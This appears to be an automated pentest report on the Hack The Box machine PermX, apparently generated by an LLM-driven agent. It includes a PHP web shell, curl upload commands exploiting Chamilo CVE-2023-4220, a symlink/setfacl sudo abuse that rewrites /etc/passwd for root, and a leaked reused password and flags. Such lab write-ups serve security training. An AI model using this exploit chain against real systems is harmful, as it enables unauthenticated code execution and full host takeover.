# PermX (HTB machine 613)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T15:00:33Z, IP `10.129.137.176`
- **ArTeX task** 46
- **User flag** `869fed918c34af905ab874ae0f96dec4` — accepted
- **Root flag** `fafdfc8b57c5b05d53568ac1bf6f4277` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 75 blobs referencing `10.129.137.176`.
- ArTeX task `46`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated file upload in Chamilo bigUpload.php on lms.permx.htb leads to remote code execution as www-data (finding #89, `unrestricted_file_upload (CVE-2023-4220)`)
  - **high** — User mtz can run /opt/acl.sh via NOPASSWD sudo; symlink to /etc/passwd grants mtz rwx on the file, allowing a uid-0 account and root compromise (finding #90, `sudo_misconfiguration / symlink ACL abuse (privilege escalation)`)
  - **high** — Chamilo configuration.php exposes DB password that is reused as system user mtz's password, giving SSH access and user.txt (finding #91, `credential_exposure / password reuse`)

## Evidence-backed expansion

### Enumeration

- Host / asset: 10.129.137.176 — vhost lms.permx.htb (Apache/2.4.52 on Ubuntu) (finding #89)
- Product: Chamilo LMS (<meta name="generator" content="Chamilo 1">, title PermX - LMS - Portal) (finding #89)
- Vulnerable endpoint: POST /main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported (finding #89)
- Parameter: multipart field bigUploadFile (+ attacker-controlled filename) (finding #89)
- Write location: /main/inc/lib/javascript/bigupload/files/ (and files/thumbnails/ for the same component) (finding #89)
- Auth required: none (finding #89)
- Related endpoints observed: /main/inc/lib/javascript/bigupload/files/ → HTTP 200, directory listing; /main/install/ → HTTP 200 (installer reachable) (finding #89)
- Asset: permx / 10.129.137.176 (assets 513, 527), Linux, SSH (22) and HTTP (80, Chamilo LMS vhosts). (finding #90)
- Interface: local sudo rule (ALL : ALL) NOPASSWD: <redacted> for the user mtz; the script itself (/opt/acl.sh) and its use of setfacl as root. (finding #90)
- Parameter: the file/target argument (3rd positional) of acl.sh, plus attacker-chosen user/perm. (finding #90)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #89 (critical, `unrestricted_file_upload (CVE-2023-4220)`) — Unauthenticated file upload in Chamilo bigUpload.php on lms.permx.htb leads to remote code execution as www-data**
- **Attack path:** The Chamilo LMS instance served as lms.permx.htb on 10.129.137.176 exposes the legacy bigUpload.php AJAX upload handler at /main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported, which accepts file uploads without any session/authentication check and writes them into a web-served directory (/main/inc/lib/javascript/bigupload/files/) using the client-supplied filename. Uploading a .php file therefore yields unauthenticated remote code execution as the web server user www-data (CVE-2023-4220 class).
- **Reproduction / commands:** (1) Resolve the vhost (no DNS on the box, so pin it locally): echo "10.129.137.176 permx.htb lms.permx.htb www.permx.htb" >> /etc/hosts (2) Confirm the upload handler is reachable and unauthenticated: curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' -H 'Host: lms.permx.htb' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported' → 200 (3) Build a minimal PHP web shell: printf '<?php system($_GET["c"]); ?>' > sh.php (4) Upload it with no cookies or credentials at all: curl --noproxy '*' -s -H 'Host: lms.permx.htb' -F 'bigUploadFile=@sh.php;filename=sh.php' 'http://10.129.137.176/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported' → The file has successfully …

**Finding #90 (high, `sudo_misconfiguration / symlink ACL abuse (privilege escalation)`) — User mtz can run /opt/acl.sh via NOPASSWD sudo; symlink to /etc/passwd grants mtz rwx on the file, allowing a uid-0 account and root compromise**
- **Attack path:** User mtz on the HTB host permx (10.129.137.176) is allowed to run /opt/acl.sh as root through a NOPASSWD sudoers rule. The script only checks that the supplied path starts with /home/mtz/ and passes a shell [ -f ] test, then runs setfacl as root. A symlink in /home/mtz/ satisfies both checks while the ACL is applied to the *resolved* target, so mtz obtained rwx on /etc/passwd, edited the passwd database, and executed commands as uid=0(root), reading /root/root.txt.
- **Reproduction / commands:** (1) Confirm the sudo grant: ssh mtz@10.129.137.176 # then: id; sudo -l (2) Read the helper script to identify the validation weakness: (3) Point a /home/mtz/-prefixed symlink at the passwd database and let root run setfacl on it: sudo /opt/acl.sh mtz rwx /home/mtz/pp # RC=0 getfacl /etc/passwd # -> user:mtz:rwx mask::rwx (4) Abuse the write grant to add a uid-0 account (and/or promote mtz to uid 0): echo 'pwnx:<hash omitted> >> /etc/passwd grep -vE '^(TEST | pwnx:)' /etc/passwd | sed 's/^mtz:x:1000:1000:/mtz:x:0:0:/' > /home/mtz/pw5 cat /home/mtz/pw5 > /etc/passwd grep -E '^mtz:' …

**Finding #91 (high, `credential_exposure / password reuse`) — Chamilo configuration.php exposes DB password that is reused as system user mtz's password, giving SSH access and user.txt**
- **Attack path:** The Chamilo LMS installation on lms.permx.htb stores the MySQL credentials in plaintext in /var/www/chamilo/app/config/configuration.php. The DB password 03F6lY3uXAP2bkW8 is reused as the operating-system account password for local user mtz (uid 1000), so a web-tier file read becomes a full interactive SSH shell as a non-privileged system user.
- **Reproduction / commands:** (1) Add the vhost to the local resolver: echo "10.129.137.176 permx.htb lms.permx.htb www.permx.htb" >> /etc/hosts. (2) Confirm the web shell on the LMS vhost (uses the bigUpload flaw, finding #89). Locally the payload sh.php was uploaded with: curl --noproxy '*' -H 'Host: lms.permx.htb' -F 'bigUploadFile=@sh.php;filename=sh.php' … (3) Read the credential out of the application config through the shell: (4) Reuse the leaked password over SSH (the container has no ssh binary, so paramiko was used): python3 sshcmd.py mtz '03F6lY3uXAP2bkW8' 'id; cat ~/user.txt'

### Privilege escalation

- **Finding #90 (high) — User mtz can run /opt/acl.sh via NOPASSWD sudo; symlink to /etc/passwd grants mtz rwx on the file, allowing a uid-0 account and root compromise:** User mtz on the HTB host permx (10.129.137.176) is allowed to run /opt/acl.sh as root through a NOPASSWD sudoers rule. The script only checks that the supplied path starts with /home/mtz/ and passes a shell [ -f ] test, then runs setfacl as root. A symlink in /home/mtz/ satisfies both checks while the ACL is applied to the *resolved* target, so mtz obtained rwx on /etc/passwd, edited the passwd database, and executed commands as uid=0(root), reading /root/root.txt.
- **Finding #91 (high) — Chamilo configuration.php exposes DB password that is reused as system user mtz's password, giving SSH access and user.txt:** The Chamilo LMS installation on lms.permx.htb stores the MySQL credentials in plaintext in /var/www/chamilo/app/config/configuration.php. The DB password 03F6lY3uXAP2bkW8 is reused as the operating-system account password for local user mtz (uid 1000), so a web-tier file read becomes a full interactive SSH shell as a non-privileged system user.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 613).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=46` has status `done`, completed `2026-11-26T15:06:22.723608+00:00`.
- Findings recorded for this task: 3 (finding IDs #89, #90, #91).
- Measured impact recorded in finding reports: #89: 1 of 1 upload attempts succeeded without a session cookie (HTTP 200, body The file has successfully been uploaded.), i.e. the endpoint has zero authentication enforcement. 4 of 4 command payloads sent through the uploaded shell executed and returned output (id … | #90: 1 of 1 symlink target tested bypassed the path validation (/home/mtz/pp → /etc/passwd), RC=0 from sudo /opt/acl.sh mtz rwx /home/mtz/pp. getfacl /etc/passwd returned user:mtz:rwx with mask::rwx — a write grant on the root-owned passwd database, confirmed live. Attacker outcome …

### Source references

- Queue entry: `notes/queue.json` (id 613, slug `permx-613`, state `solved`, retired `true`).
- Task record: `data/tasks/46/` (8 files; task name `HTB PermX (10.129.137.176)`).
- Local ARTEX task DB findings: #89, #90, #91.
- Captured transcripts: `data/transcripts/conv-90.jsonl`, `data/transcripts/conv-91.jsonl`, `data/transcripts/conv-92.jsonl`, `data/transcripts/exp46-planner.jsonl`, `data/transcripts/exp46-worker-i604.jsonl`, `data/transcripts/exp46-worker-i611.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 75 blobs referencing `10.129.137.176`.
- Historical ARTEX run log: `.work/logs/box-613.log` (main checkout).
